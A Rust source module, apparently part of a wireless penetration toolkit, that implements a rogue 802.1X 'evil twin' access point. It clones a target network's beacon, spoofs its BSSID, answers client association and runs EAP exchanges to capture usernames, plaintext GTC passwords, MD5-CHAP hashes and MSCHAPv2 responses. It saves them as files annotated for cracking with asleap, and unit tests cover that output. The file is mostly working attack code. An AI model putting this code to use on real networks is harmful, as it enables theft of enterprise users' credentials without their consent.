//! EnterpriseCampaign: the rogue 802.1X twin that captures enterprise credentials over
//! EAP (port of `campaigns/enterprise/campaign.py`).
//!
//! EAPHammer-parity campaign (EAPHammer-PARITY 3.2 item 7): clone the target's beacon
//! under the target's (or a spoofed) BSSID, answer probe/auth/assoc, and run the Pass
//! 1/2 EAP engine over EAPOL Type-0 for every station that associates with an enterprise
//! AKM. Credentials land as plaintext files under `captures/`; the radio is released once
//! every EAP station has been deauthed out of its exchange and at least one capture
//! landed (the EvilTwin auto-stop shape).
//!
//! Typed differences vs the baseline:
//!
//! - Certificate provisioning (`cert.load_or_create`, once per run, off the event loop):
//!   the workspace cannot provision — no RSA/X.509 stack and no TLS consumer (see
//!   [`crate::eap::cert`]). The campaign still derives the identity pair from the SSID
//!   (`cert_names_for`) and calls the provisioning seam; the typed gap is logged and the
//!   PEAP path runs on the fake TLS seam, so the mechanism is exercised end to end but a
//!   real supplicant cannot complete a real handshake. The cleartext strategy needs no
//!   certificate and captures for real.
//! - asyncio tasks become the campaign's worker-thread loop (ADR-0002): one 100 ms poll
//!   drains the RX queue, ticks every responder deadline and injects; `check_auto_stop`
//!   is consulted in-loop at the baseline's await-equivalent points.
//! - `array.select_iface` is the injectable [`IfaceSelector`]; the radio lease is the
//!   [`RadioArray`] one (active monitor for the fake MAC).
//! - The baseline's `beacon_clone` rewrites the RSN IE to a single PSK AKM even for the
//!   enterprise twin (a shared-helper quirk of the baseline, `dot11/ap.py`); this port
//!   keeps that behaviour verbatim rather than "fixing" it mid-port.

use std::collections::VecDeque;
use std::io;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;

use wifit3_protocol::ap::beacon_clone;
use wifit3_protocol::mac::str_to_mac;
use wifit3_protocol::packet::Packet;
use wifit3_storage::save::fresh_path;
use wifit3_types::dot11::is_enterprise_akm;
use wifit3_types::models::AccessPoint;
use wifit3_types::newtypes::Channel;
use wifit3_wireless::radio::{LeaseSpec, RadioArray, RadioInterface};

use crate::campaign::{Campaign, CampaignContext};
use crate::eap::cert;
use crate::eap::inner::Capture;
use crate::enterprise::responder::{EnterpriseOptions, EnterpriseResponder};

/// The campaign's poll cadence: fine enough for the 100 TU beacon period, coarse enough
/// to stay idle-friendly (the baseline's responder watchdog polls at 250 ms; the beacon
/// task runs at 102.4 ms — one loop carries both).
const POLL: Duration = Duration::from_millis(100);

/// The SSID-derived certificate identity pair (campaign.py `cert_names_for`); the
/// validators live in [`crate::eap::cert`].
pub use crate::eap::cert::cert_names_for;

/// One captured record rendered as human-readable + crack-tool-ready lines.
fn capture_lines(cap: &Capture) -> Vec<String> {
    let hex = |bytes: &[u8]| bytes.iter().map(|b| format!("{b:02x}")).collect::<String>();
    match cap.method.as_str() {
        "identity" => vec![format!("Identity: {}", cap.username.as_deref().unwrap_or(""))],
        "gtc" => match std::str::from_utf8(&cap.secret) {
            Ok(password) => vec![format!("GTC password: {password}")],
            Err(_) => vec![format!("GTC password: {}", hex(&cap.secret))],
        },
        "md5" => vec![
            "MD5 CHAP:".to_string(),
            format!("  identifier: {}", cap.identifier),
            format!("  challenge:  {}", hex(&cap.challenge)),
            format!("  hash:       {}", hex(&cap.secret)),
        ],
        "mschapv2" => vec![
            "MSCHAPv2 (PEAPv1):".to_string(),
            format!("  username:       {}", cap.username.as_deref().unwrap_or("")),
            format!(
                "  challenge_hash: {}   # SHA1(peer||auth||user)[:8], RFC 2759 8.2",
                hex(&cap.challenge_hash)
            ),
            format!("  peer_challenge: {}", hex(&cap.peer_challenge)),
            format!("  auth_challenge: {}", hex(&cap.auth_challenge)),
            format!("  nt_response:    {}", hex(&cap.secret)),
            "  # crack with asleap (the ChallengeHash above is its input)".to_string(),
        ],
        _ => vec![format!("{}: {}", cap.method, hex(&cap.secret))],
    }
}

/// Write one credential file per captured exchange to `captures_dir` (gitignored), named
/// like every other capture artifact. Always a new file — a repeat capture of the same
/// client is a new event, not a dedupe hit.
pub fn save_enterprise_captures(
    captures_dir: &Path,
    ssid: Option<&str>,
    bssid: &str,
    client_mac: &str,
    captures: &[Capture],
) -> io::Result<PathBuf> {
    std::fs::create_dir_all(captures_dir)?;
    let path = fresh_path(captures_dir, ssid, bssid, "_eap_creds.txt", None);
    let mut lines = vec![
        format!("SSID:  {}", ssid.unwrap_or("<hidden>")),
        format!("BSSID: {bssid}"),
        format!("Client: {client_mac}"),
        String::new(),
    ];
    for cap in captures {
        lines.extend(capture_lines(cap));
    }
    let mut text = lines.join("\n");
    text.push('\n');
    std::fs::write(&path, text)?;
    Ok(path)
}

/// The modal's output: where the twin lives, and with which inner methods.
#[derive(Debug, Clone)]
pub struct EnterpriseInput {
    /// The channel the twin beacon runs on.
    pub host_channel: Channel,
    /// The twin's BSSID; `None` mirrors the target's (the baseline's empty default).
    pub host_bssid: Option<String>,
    /// INNER_STRATEGIES name (`crate::eap::strategy`).
    pub inner_strategy: String,
    /// Outer negotiation strategy: "peap" (default) or "cleartext".
    pub strategy: String,
}

impl Default for EnterpriseInput {
    fn default() -> Self {
        Self {
            host_channel: Channel::from(1u8),
            host_bssid: None,
            inner_strategy: "balanced".to_string(),
            strategy: "peap".to_string(),
        }
    }
}

/// The enterprise campaign: owns the radio lease, the responder, and the capture saves.
pub struct EnterpriseCampaign {
    array: Box<dyn RadioArray + Send>,
    ap: AccessPoint,
    input: EnterpriseInput,
    captures_dir: Option<PathBuf>,
    twin_beacon: Vec<u8>,
    host_bssid: [u8; 6],
    host_bssid_str: String,
    same_bssid: bool,
    responder: Option<EnterpriseResponder>,
    captured: Arc<AtomicBool>,
    saved_paths: Arc<Mutex<Vec<PathBuf>>>,
    total_captures: Arc<Mutex<Vec<Capture>>>,
    rx_id: Option<u64>,
    strays_ignored: bool,
}

impl EnterpriseCampaign {
    pub fn new(
        array: Box<dyn RadioArray + Send>,
        ap: AccessPoint,
        input: EnterpriseInput,
        captures_dir: Option<PathBuf>,
    ) -> Result<Self, String> {
        if ap.last_beacon_frame.is_none() {
            return Err("Enterprise needs a captured beacon to clone; none seen yet.".to_string());
        }
        if ap.ssid.is_none() {
            return Err("Enterprise needs a known SSID: target is hidden.".to_string());
        }
        let host_bssid_str = match &input.host_bssid {
            Some(bssid) => bssid.to_lowercase(),
            None => ap.bssid.to_string(),
        };
        let host_bssid =
            str_to_mac(&host_bssid_str).map_err(|error| format!("invalid host BSSID: {error}"))?;
        let same_bssid = host_bssid == ap.bssid.bytes();
        let twin_beacon = beacon_clone(
            ap.last_beacon_frame.as_deref().unwrap_or(&[]),
            i32::from(u8::from(input.host_channel)),
            if same_bssid { None } else { Some(&host_bssid) },
        )
        .map_err(|error| format!("beacon clone failed: {error}"))?;
        Ok(Self {
            array,
            ap,
            input,
            captures_dir,
            twin_beacon,
            host_bssid,
            host_bssid_str,
            same_bssid,
            responder: None,
            captured: Arc::new(AtomicBool::new(false)),
            saved_paths: Arc::new(Mutex::new(Vec::new())),
            total_captures: Arc::new(Mutex::new(Vec::new())),
            rx_id: None,
            strays_ignored: false,
        })
    }

    /// Every path this run saved (the baseline's `saved_paths`).
    pub fn saved_paths(&self) -> Vec<PathBuf> {
        self.saved_paths.lock().unwrap_or_else(|p| p.into_inner()).clone()
    }

    /// Whether at least one exchange landed a method credential (the baseline's
    /// `captured`).
    pub fn captured(&self) -> bool {
        self.captured.load(Ordering::SeqCst)
    }

    fn captures_root(&self) -> PathBuf {
        self.captures_dir.clone().unwrap_or_else(|| PathBuf::from("captures"))
    }
}

impl Campaign for EnterpriseCampaign {
    fn key(&self) -> &'static str {
        "enterprise"
    }

    fn button_id(&self) -> Option<&'static str> {
        Some("btn-enterprise")
    }

    fn idle_label(&self) -> &'static str {
        "Enterprise"
    }

    fn run_label(&self) -> &'static str {
        "Stop Enterprise"
    }

    fn idle_variant(&self) -> &'static str {
        "primary"
    }

    fn run_variant(&self) -> &'static str {
        "error"
    }

    fn visible(ap: &AccessPoint) -> bool {
        ap.ssid.is_some() && ap.akm_suites.iter().any(|&akm| is_enterprise_akm(akm))
    }

    fn ineligible_reason(ap: &AccessPoint) -> Option<String> {
        if !ap.akm_suites.iter().any(|&akm| is_enterprise_akm(akm)) {
            return Some("Needs an enterprise (802.1X) network".to_string());
        }
        if !ap.rsn_valid {
            return Some("Needs a WPA2/WPA3 network".to_string());
        }
        if ap.last_beacon_frame.is_none() {
            return Some("no beacon captured yet".to_string());
        }
        None
    }

    fn channel(&self) -> Option<Channel> {
        Some(self.input.host_channel)
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        // Provision the server certificate identity once per run (PEAP only). The
        // workspace cannot provision without a TLS stack: the typed gap is logged and
        // the PEAP path runs on the fake seam (mechanism-complete, no real cipher).
        let (cn, sans) = cert_names_for(self.ap.ssid.as_deref());
        if self.input.strategy == "peap" {
            if let Err(error) = cert::load_or_create(&cert::default_cert_dir(), &cn, &sans) {
                cx.log(format!("enterprise: {error}"));
            }
        }

        let mut lease = self
            .array
            .lease(LeaseSpec {
                channel: self.input.host_channel,
                bssid: Some(self.ap.bssid),
                enable_rx_acks: false,
                active_monitor: true,
            })
            .map_err(|error| error.to_string())?;
        lease
            .interface()
            .set_fake_mac(self.host_bssid, Some(self.host_bssid))
            .map_err(|error| error.to_string())?;

        // RX queue: the radio thread pushes, this loop drains.
        let queue: Arc<Mutex<VecDeque<Packet>>> = Arc::new(Mutex::new(VecDeque::new()));
        let slot = Arc::clone(&queue);
        let rx_id = lease.interface().register_rx_callback(Arc::new(move |pkt: Packet| {
            if let Ok(mut pending) = slot.lock() {
                pending.push_back(pkt);
            }
        }));
        self.rx_id = Some(rx_id);

        // The capture callback saves synchronously (the engine is done with the exchange
        // once this fires) and remembers the deliverable for the auto-stop check.
        let captured = Arc::clone(&self.captured);
        let saved = Arc::clone(&self.saved_paths);
        let total = Arc::clone(&self.total_captures);
        let root = self.captures_root();
        let ssid_for_save = self.ap.ssid.clone();
        let bssid_for_save = self.ap.bssid.to_string();
        let on_capture = Box::new(move |client: String, caps: Vec<Capture>| {
            match save_enterprise_captures(
                &root,
                ssid_for_save.as_deref(),
                &bssid_for_save,
                &client,
                &caps,
            ) {
                Ok(path) => {
                    tracing::info!(
                        "enterprise: captured {} credential(s) from {client} -> {}",
                        caps.len(),
                        path.display()
                    );
                    if let Ok(mut paths) = saved.lock() {
                        paths.push(path);
                    }
                    if let Ok(mut all) = total.lock() {
                        all.extend(caps);
                    }
                    captured.store(true, Ordering::SeqCst);
                }
                Err(error) => {
                    tracing::error!("enterprise: capture save failed for {client}: {error}");
                }
            }
        });

        let ssid_bytes =
            self.ap.ssid_bytes.as_ref().map(|ssid| ssid.as_bytes().to_vec()).unwrap_or_default();
        let responder = EnterpriseResponder::new(
            self.host_bssid,
            ssid_bytes,
            self.input.host_channel,
            self.twin_beacon.clone(),
            EnterpriseOptions {
                strategy: self.input.strategy.clone(),
                inner_strategy: self.input.inner_strategy.clone(),
                on_capture: Some(on_capture),
                ..Default::default()
            },
        )?;
        self.responder = Some(responder);

        // Array hooks (the baseline's campaign wiring): mirror the BSSID by ignoring
        // stray beacons, or mark the twin and record it in the sink.
        if self.same_bssid {
            self.array.ignore_stray_beacons(&self.host_bssid_str, self.input.host_channel);
            self.strays_ignored = true;
        } else {
            self.array.mark_evil_twin(&self.host_bssid_str);
            self.array.record_injected_beacon(
                &self.twin_beacon,
                lease.interface().name(),
                self.input.host_channel,
            );
        }

        cx.log(crate::treelog::branch(&format!(
            "Enterprise twin on CH {} ({})",
            u8::from(self.input.host_channel),
            self.host_bssid_str
        )));

        // One loop carries the baseline's beacon task + watchdog + retransmit tasks:
        // drain RX, tick every deadline, inject, consult auto-stop.
        while !cx.stopped() {
            let drained: Vec<Packet> = {
                let mut pending = queue.lock().unwrap_or_else(|p| p.into_inner());
                pending.drain(..).collect()
            };
            for pkt in &drained {
                let frames =
                    self.responder.as_mut().map_or(Vec::new(), |responder| responder.on_rx(pkt));
                for frame in frames {
                    if let Err(error) = lease.interface().send_no_wait(&frame) {
                        tracing::debug!("enterprise: inject failed: {error}");
                    }
                }
            }
            let frames = self.responder.as_mut().map_or(Vec::new(), |responder| responder.tick());
            for frame in frames {
                if let Err(error) = lease.interface().send_no_wait(&frame) {
                    tracing::debug!("enterprise: inject failed: {error}");
                }
            }
            if self.check_auto_stop() {
                break;
            }
            thread::sleep(POLL);
        }

        // Teardown while the lease is still open (the baseline's `teardown`): drop the
        // RX hook, restore the channel, un-ignore the BSSID.
        self.finish(lease.interface())?;
        Ok(())
    }

    fn teardown(&mut self) -> Result<(), String> {
        // loop_body already tore down with the lease open; this is the crash-path
        // backstop for state the lease cannot reach.
        if self.strays_ignored {
            self.array.stop_ignoring_stray_beacons(&self.host_bssid_str);
            self.strays_ignored = false;
        }
        self.responder = None;
        Ok(())
    }

    fn check_auto_stop(&mut self) -> bool {
        self.captured.load(Ordering::SeqCst)
            && self.responder.as_ref().is_some_and(|responder| responder.all_eap_done())
    }
}

impl EnterpriseCampaign {
    /// The shared teardown: unregister the RX hook, restore the target channel, stop
    /// ignoring stray beacons. Idempotent; called with the lease still open (the
    /// baseline's `teardown`, minus the responder stop the lease Drop already covers).
    fn finish(&mut self, iface: &mut dyn RadioInterface) -> Result<(), String> {
        if let Some(rx_id) = self.rx_id.take() {
            iface.unregister_rx_callback(rx_id);
        }
        // The baseline restores the host interface to the target channel on teardown.
        if let Err(error) = iface.set_channel(self.ap.channel) {
            tracing::debug!("enterprise: channel restore failed: {error}");
        }
        if self.strays_ignored {
            self.array.stop_ignoring_stray_beacons(&self.host_bssid_str);
            self.strays_ignored = false;
        }
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::eap::inner::Capture;

    fn capture(method: &str) -> Capture {
        Capture::new(method, Some("alice".to_string()), b"secret".to_vec(), Vec::new())
    }

    #[test]
    fn capture_lines_render_every_method() {
        let mut identity = capture("identity");
        identity.username = Some("alice".to_string());
        let lines = capture_lines(&identity);
        assert_eq!(lines, vec!["Identity: alice"]);

        let lines = capture_lines(&capture("gtc"));
        assert_eq!(lines, vec!["GTC password: secret"]);

        let mut md5 = capture("md5");
        md5.identifier = 7;
        md5.challenge = vec![0xAB; 16];
        let lines = capture_lines(&md5);
        assert_eq!(lines[0], "MD5 CHAP:");
        assert_eq!(lines[1], "  identifier: 7");
        assert_eq!(lines[2], "  challenge:  abababababababababababababababab");
        assert!(lines[3].starts_with("  hash:       "));

        let mut mschap = capture("mschapv2");
        mschap.challenge_hash = vec![1, 2, 3, 4, 5, 6, 7, 8];
        mschap.peer_challenge = vec![0xFF; 16];
        mschap.auth_challenge = vec![0xEE; 16];
        let lines = capture_lines(&mschap);
        assert_eq!(lines[0], "MSCHAPv2 (PEAPv1):");
        assert!(lines[2].contains("0102030405060708"));
        assert!(lines[2].contains("RFC 2759 8.2"));
        assert!(lines[6].contains("asleap"));

        let lines = capture_lines(&capture("custom"));
        assert_eq!(lines, vec!["custom: 736563726574"]);
    }

    #[test]
    fn gtc_lines_fall_back_to_hex_on_non_utf8() {
        let mut cap = capture("gtc");
        cap.secret = vec![0xFF, 0xFE];
        let lines = capture_lines(&cap);
        assert_eq!(lines, vec!["GTC password: fffe"]);
    }

    #[test]
    fn save_writes_the_header_and_every_record() {
        let dir = std::env::temp_dir().join(format!("wifit3-eap-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let mut caps = vec![capture("identity")];
        caps.push(capture("gtc"));
        let path = save_enterprise_captures(
            &dir,
            Some("CorpWiFi"),
            "aa:bb:cc:dd:ee:ff",
            "02:11:22:33:44:55",
            &caps,
        )
        .unwrap();
        let text = std::fs::read_to_string(&path).unwrap();
        assert!(text.starts_with(
            "SSID:  CorpWiFi\nBSSID: aa:bb:cc:dd:ee:ff\nClient: 02:11:22:33:44:55\n\n"
        ));
        assert!(text.contains("Identity: alice"));
        assert!(text.contains("GTC password: secret"));
        // A repeat capture of the same client is a new file, not a dedupe hit.
        let second = save_enterprise_captures(
            &dir,
            Some("CorpWiFi"),
            "aa:bb:cc:dd:ee:ff",
            "02:11:22:33:44:55",
            &caps,
        )
        .unwrap();
        assert_ne!(path, second);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn hidden_ssid_writes_the_placeholder() {
        let dir = std::env::temp_dir().join(format!("wifit3-eap-hidden-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let path =
            save_enterprise_captures(&dir, None, "aa:bb:cc:dd:ee:ff", "c", &[capture("gtc")])
                .unwrap();
        let text = std::fs::read_to_string(&path).unwrap();
        assert!(text.starts_with("SSID:  <hidden>\n"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn cert_names_for_is_the_ssid_derived_identity() {
        // The campaign re-exports the eap::cert validator pair.
        assert_eq!(
            cert_names_for(Some("CorpWiFi")),
            ("CorpWiFi".to_string(), vec!["CorpWiFi".to_string()])
        );
        assert_eq!(
            cert_names_for(Some("My WiFi")),
            (cert::DEFAULT_CERT_IDENTITY.to_string(), Vec::new())
        );
    }
}
